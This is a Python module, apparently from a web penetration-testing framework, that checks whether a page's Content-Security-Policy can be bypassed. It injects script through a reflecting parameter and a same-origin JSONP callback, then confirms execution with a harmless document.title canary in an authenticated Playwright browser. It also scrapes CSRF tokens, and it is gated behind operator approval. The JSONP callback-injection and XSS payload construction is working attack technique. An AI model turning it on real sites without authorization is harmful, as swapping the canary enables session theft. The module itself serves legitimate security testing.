"""Does the page's CSP stop a same-origin script from executing?

Reading an allowlist is not a test: ``script-src 'self'`` looks strict and still
permits every script the origin serves, including a JSONP endpoint that reflects
a caller-chosen callback.  This probe sends a real script through the page's own
sink and asks the browser whether it ran.  The canary is a harmless
``document.title`` assignment; no cookie, storage or account value is read.

The profile supplies the *shape* of the sink, never the detection rule::

    settings.csp_execution = {
        "path": "/search",          # page that reflects the parameter
        "param": "q",               # the parameter the page writes into HTML
        "method": "POST",           # GET or POST (default POST)
        "jsonp_url": "/api/jsonp",  # same-origin endpoint that reflects callback
        "modes": ["raw", "src", "inline"]  # raw/src need JSONP; inline needs unsafe-inline
    }

``raw`` is for a page that writes the value into the document as markup; ``src``
is for a page that already places the value inside a ``<script src=...>``
attribute; ``inline`` is for a page that allows inline script.  All are tried
because the same page can be reachable through more than one shape.

The JSONP endpoint is first checked read-only: it must return the supplied
callback name with a JavaScript content type.  Without that primitive a
same-origin script cannot carry the canary, and the result is ``blocked``, not a
negative.  The final confirmation is the canary in ``document.title`` after the
real form submit; a reflected payload that never ran is a ``candidate`` with the
CSP violation recorded by the browser when one exists.

Executing a script is critical even when the script only sets a title, so the
module is gated.  Without ``ctx.allow_critical`` it returns a ready-to-run
dossier and opens no browser.
"""
from __future__ import annotations

import html
import importlib.util
import re
import urllib.parse
import uuid

from app.capabilities.base import (
    Context,
    ReadyRequest,
    Result,
    dossier,
    text,
)

NAME = "csp_execution_probe"
CATEGORY = "CONFIG"
MODE = "gated"
CRITICAL = True

_FORM = re.compile(r"(?is)<form\b([^>]*)>(.*?)</form>")
_INPUT = re.compile(r"(?is)<input\b([^>]*)>")
_NAME = re.compile(r"(?i)\bname\s*=\s*['\"]?([^'\"\s>]+)")
_VALUE = re.compile(r"(?i)\bvalue\s*=\s*['\"]([^'\"]*)['\"]")
_TYPE = re.compile(r"(?i)\btype\s*=\s*['\"]?([a-z]+)")
_TOKEN_NAME = re.compile(
    r"(?i)(?:csrf|xsrf)|(?:^|[_\-])token$|__requestverificationtoken")


def _playwright_error() -> str:
    if importlib.util.find_spec("playwright") is None:
        return "ModuleNotFoundError: No module named 'playwright'"
    try:
        from playwright.sync_api import sync_playwright  # noqa: F401
    except Exception as exc:
        return f"{type(exc).__name__}: {exc}"
    return ""


def _setting(ctx: Context, name: str, default=None):
    value = ctx.setting(name)
    return default if value in (None, "") else value


def _spec(ctx: Context) -> dict:
    raw = ctx.setting("csp_execution") or {}
    return raw if isinstance(raw, dict) else {}


def _method(ctx: Context, spec: dict) -> str:
    return str(spec.get("method") or _setting(ctx, "csp_method", "POST")).upper()


def _path(ctx: Context, spec: dict) -> str:
    return str(spec.get("path") or ctx.route("csp") or "/")


def _param(ctx: Context, spec: dict) -> str:
    return str(spec.get("param") or _setting(ctx, "csp_param", "include"))


def _jsonp(ctx: Context, spec: dict) -> str:
    return str(spec.get("jsonp_url") or _setting(ctx, "csp_jsonp_url", ""))


def _modes(ctx: Context, spec: dict) -> list[str]:
    raw = spec.get("modes") or _setting(ctx, "csp_modes", ["raw", "src"])
    if isinstance(raw, str):
        raw = [raw]
    modes = [str(item).lower() for item in raw
             if str(item).lower() in ("raw", "src", "inline")]
    return modes or ["raw", "src"]


def _policy(resp: dict) -> str:
    headers = {str(key).lower(): str(value)
               for key, value in (resp.get("headers") or {}).items()}
    return headers.get("content-security-policy", "")


def _same_origin(url: str, base: str) -> bool:
    left = urllib.parse.urlsplit(url)
    right = urllib.parse.urlsplit(base)
    return (left.scheme, left.netloc.lower()) == (right.scheme, right.netloc.lower())


def _jsonp_url(page_url: str, jsonp: str) -> str:
    if jsonp.lower().startswith(("http://", "https://")):
        return jsonp
    return urllib.parse.urljoin(page_url, jsonp)


def _hidden_token(body: str) -> tuple[str, str]:
    """A hidden token the sink may require, scraped from the same page."""
    for attrs in _INPUT.findall(body):
        kind = (_TYPE.search(attrs) or [None, "text"])[1].lower()
        if kind != "hidden":
            continue
        name = _NAME.search(attrs)
        value = _VALUE.search(attrs)
        if name and value and _TOKEN_NAME.search(name.group(1)):
            return name.group(1), value.group(1)
    return "", ""


def _post_body(param: str, value: str, extra: dict) -> str:
    body = {str(key): str(val) for key, val in (extra or {}).items()}
    body[param] = value
    return urllib.parse.urlencode(body)


def _submit_js() -> str:
    return """([action, name, value, extra]) => {
      const form = document.createElement('form');
      form.method = 'POST';
      form.action = action;
      const add = (key, val) => {
        const input = document.createElement('input');
        input.type = 'hidden';
        input.name = key;
        input.value = val;
        form.appendChild(input);
      };
      Object.keys(extra || {}).forEach((key) => add(key, extra[key]));
      add(name, value);
      document.body.appendChild(form);
      form.submit();
      return true;
    }"""


def _dossier(ctx: Context, page: str, param: str, payload: str,
             method: str, extra: dict, reason: str) -> Result:
    body = _post_body(param, payload, extra) if method == "POST" else None
    url = page if method != "POST" else page
    return dossier(
        NAME, CATEGORY, ctx,
        "A same-origin script executes under the page's CSP",
        [
            "open the page in the authenticated browser",
            "submit the payload through the page's own sink",
            "confirm the unique title marker is set; a reflected payload that "
            "never ran is not a bypass",
        ],
        reason,
        requests=[ReadyRequest(
            method, url,
            headers={"Content-Type": "application/x-www-form-urlencoded"}
            if method == "POST" else {},
            body=body)],
        expected=("The page title becomes UDJAT_CSP_<token>; the same-origin "
                  "script loaded and executed under the policy."),
        false_positive=("A title marker echoed in the body but absent from the "
                        "live title is a reflection, not execution. CSP "
                        "violation events name the directive that blocked it."),
        limits=[
            "The script only assigns document.title; it reads no cookie or "
            "storage value and changes no server state.",
            "The JSONP endpoint must reflect the callback; without it the "
            "probe reports blocked rather than guessing.",
            "Use a disposable test account for the authenticated session.",
        ])


def run(ctx: Context) -> list[Result]:
    spec = _spec(ctx)
    page = ctx.url(_path(ctx, spec))
    param = _param(ctx, spec)
    method = _method(ctx, spec)
    jsonp = _jsonp(ctx, spec)
    modes = _modes(ctx, spec)
    needs_jsonp = any(mode in ("raw", "src") for mode in modes)
    if needs_jsonp and not jsonp and "inline" not in modes:
        return [Result(
            NAME, CATEGORY, "blocked",
            "No same-origin script primitive is configured",
            "settings.csp_execution.jsonp_url (or a discovered JSONP route) "
            "is required for raw/src modes; add the inline mode only when "
            "the page's policy allows inline script",
            url=page)]
    if not jsonp:
        # An inline-only profile still asks the browser to run a real script;
        # raw/src cannot produce a URL without the JSONP endpoint.
        modes = [mode for mode in modes if mode == "inline"]

    baseline = ctx.get(page, headers=ctx.headers)
    status = int(baseline.get("status") or 0)
    if status == 0:
        return [Result(
            NAME, CATEGORY, "blocked",
            "The CSP page could not be fetched",
            f"GET {page}: {baseline.get('error') or 'no response'}", url=page)]
    policy = _policy(baseline)
    if not policy:
        return [Result(
            NAME, CATEGORY, "negative",
            "There is no enforced Content-Security-Policy to bypass",
            f"GET {page}: status={status}; no Content-Security-Policy header "
            "(a Report-Only policy does not block anything)", url=page,
            status=status)]

    jsonp_url = _jsonp_url(page, jsonp) if jsonp else ""
    if jsonp_url and not _same_origin(jsonp_url, page):
        return [Result(
            NAME, CATEGORY, "blocked",
            "The configured script is not same-origin",
            f"jsonp_url={jsonp_url!r} is not on {urllib.parse.urlsplit(page).netloc}; "
            "a cross-origin script cannot prove a 'self' bypass", url=page)]

    token = uuid.uuid4().hex[:12].upper()
    marker = f"UDJAT_CSP_{token}"
    # The JSONP endpoint appends ``(...)`` to this string.  ``void`` keeps the
    # trailing call valid while the assignment still runs first:
    # ``document.title='…';void({"ok":true})``.
    callback = f"document.title='{marker}';void"
    query = urllib.parse.urlencode({"callback": callback})
    script_url = (jsonp_url + ("&" if "?" in jsonp_url else "?") + query
                  if jsonp_url else "")

    # A JSONP endpoint may label its body ``application/json`` even though the
    # body is executable JavaScript.  The reflection test below is about the
    # body, not the label; the browser run is what proves the MIME policy.  An
    # ``application/json`` label with a JSONP body is exactly why reading the
    # header instead of executing would miss a real bypass.
    jsonp_ok = False
    if jsonp_url and needs_jsonp:
        probe_name = "udjatcb" + uuid.uuid4().hex[:10]
        check_url = jsonp_url + ("&" if "?" in jsonp_url else "?") + urllib.parse.urlencode(
            {"callback": probe_name})
        check = ctx.get(check_url, headers={"Accept": "application/javascript, */*"})
        check_body = text(check).lstrip()
        check_headers = {str(key).lower(): str(value)
                         for key, value in (check.get("headers") or {}).items()}
        jsonp_ok = bool(re.match(rf"^{re.escape(probe_name)}\s*\(", check_body))
        if not jsonp_ok and "inline" not in modes:
            return [Result(
                NAME, CATEGORY, "blocked",
                "The configured endpoint does not reflect a callback name",
                f"GET {check_url}: status={int(check.get('status') or 0)}, "
                f"content-type={check_headers.get('content-type') or '-'}, "
                f"bytes={len(check_body)}; a fixed wrapper cannot carry the canary",
                url=jsonp_url, status=int(check.get('status') or 0))]
        if not jsonp_ok:
            modes = [mode for mode in modes if mode == "inline"]

    if not ctx.allow_critical:
        return [_dossier(
            ctx, page, param,
            f'<script src="{html.escape(script_url, quote=True)}"></script>',
            method, spec.get("extra") or {},
            "executing a script in the target page is critical; explicit "
            "operator approval is required before this module opens a browser")]

    missing = _playwright_error()
    if missing:
        return [Result(
            NAME, CATEGORY, "blocked",
            "Playwright is not available to this interpreter",
            f"{missing}; install playwright and its Chromium build on the "
            "execution host (the Kali lab has it)", url=page)]

    try:
        from app.browser.config import ConfigError, load_config
        from app.browser.guard import NetworkGuard
        from app.browser.manager import BrowserManager
    except Exception as exc:
        return [Result(
            NAME, CATEGORY, "blocked",
            "The browser layer could not be imported",
            f"{type(exc).__name__}: {exc}", url=page)]

    extra = spec.get("extra") or {}
    if not isinstance(extra, dict):
        extra = {}
    token_name, token_value = _hidden_token(text(baseline))
    if token_name and token_value:
        extra = {**{str(k): str(v) for k, v in extra.items()},
                 token_name: token_value}
    netloc = urllib.parse.urlsplit(page).netloc.lower()
    seen: list[str] = []
    reflected = ""
    violations: list[dict] = []
    for mode in modes:
        if mode == "inline":
            payload = f"<script>document.title='{marker}';</script>"
        elif mode == "src":
            payload = script_url
        else:
            payload = f'<script src="{html.escape(script_url, quote=True)}"></script>'
        config = load_config(
            overrides=["pacing.max_pages=3", "pacing.delay_ms=0",
                       "pacing.max_rps=5", "runs.confirmations=1",
                       "methods=[GET, HEAD, POST]",
                       "timeouts.navigation_ms=15000",
                       "timeouts.settle_ms=500", "logging.level=ERROR"],
            allow_hosts=[netloc], allow_methods=[method])
        try:
            with BrowserManager(config, NetworkGuard(config),
                                cookies=_cookies(ctx), headers=_headers(ctx)) as mgr:
                with mgr.discovery_page(page, on_page=_on_page) as live:
                    live.evaluate(_submit_js(),
                                  [page, param, payload, extra])
                    try:
                        live.wait_for_load_state("domcontentloaded",
                                                 timeout=10000)
                    except Exception:
                        pass
                    live.wait_for_timeout(700)
                    title = live.title()
                    body = live.content()
                    try:
                        violations = live.evaluate("window.__UDJAT_CSP__ || []")
                    except Exception:
                        violations = []
        except ConfigError as exc:
            return [Result(NAME, CATEGORY, "blocked",
                           "The browser verifier configuration was refused",
                           f"{type(exc).__name__}: {exc}", url=page)]
        except Exception as exc:
            return [Result(NAME, CATEGORY, "blocked",
                           "The CSP browser run could not start",
                           f"{type(exc).__name__}: {exc}", url=page)]
        seen.append(f"{mode}={title!r}")
        if marker in title:
            return [Result(
                NAME, CATEGORY, "confirmed",
                "A same-origin script executed under the page's CSP",
                f"policy={policy[:180]!r}; mode={mode}; title={title!r}; "
                f"the script URL is same-origin and its callback set the "
                f"unique title marker; no cookie or storage value was read",
                url=page, status=status, critical=True,
                raw={"policy": policy, "mode": mode, "script_url": script_url,
                     "marker": marker})]
        if marker in body:
            reflected = mode

    evidence = (f"policy={policy[:180]!r}; " + "; ".join(seen)
                + f"; jsonp_reflected=True")
    if violations:
        first = violations[0] if isinstance(violations[0], dict) else {}
        evidence += (f"; csp_violation={first.get('directive') or '-'}"
                     f"/{first.get('blocked') or '-'}")
    if reflected:
        return [Result(
            NAME, CATEGORY, "candidate",
            "The payload was reflected but did not execute under the policy",
            evidence + f"; the marker is in the body only (mode={reflected}), "
            "so the response reflected it and the browser did not run it",
            url=page, status=status, critical=True,
            raw={"policy": policy, "mode": reflected, "script_url": script_url,
                 "marker": marker, "violations": violations})]
    return [Result(
        NAME, CATEGORY, "negative",
        "No same-origin script executed under the policy",
        evidence + "; the policy or the sink's context stopped the script",
        url=page, status=status, critical=True,
        raw={"policy": policy, "script_url": script_url, "marker": marker,
             "violations": violations})]


def _cookies(ctx: Context) -> list[dict[str, str]]:
    raw = ""
    for name, value in (ctx.headers or {}).items():
        if str(name).lower() == "cookie":
            raw = str(value)
    out = []
    for part in raw.split(";"):
        name, separator, value = part.strip().partition("=")
        if name and separator:
            out.append({"name": name, "value": value, "url": ctx.base_url})
    return out


def _headers(ctx: Context) -> dict[str, str]:
    return {str(name): str(value) for name, value in (ctx.headers or {}).items()
            if str(name).lower() != "cookie"}


def _on_page(page) -> None:  # noqa: ANN001 - Playwright callback
    page.add_init_script(script="""
      window.__UDJAT_CSP__ = [];
      document.addEventListener('securitypolicyviolation', (e) => {
        try {
          window.__UDJAT_CSP__.push({directive: String(e.effectiveDirective ||
            e.violatedDirective || ''), blocked: String(e.blockedURI || ''),
            sample: String(e.sample || '').slice(0, 200)});
        } catch (err) {}
      }, true);
    """)


__all__ = ["run", "NAME", "CATEGORY", "MODE", "CRITICAL"]
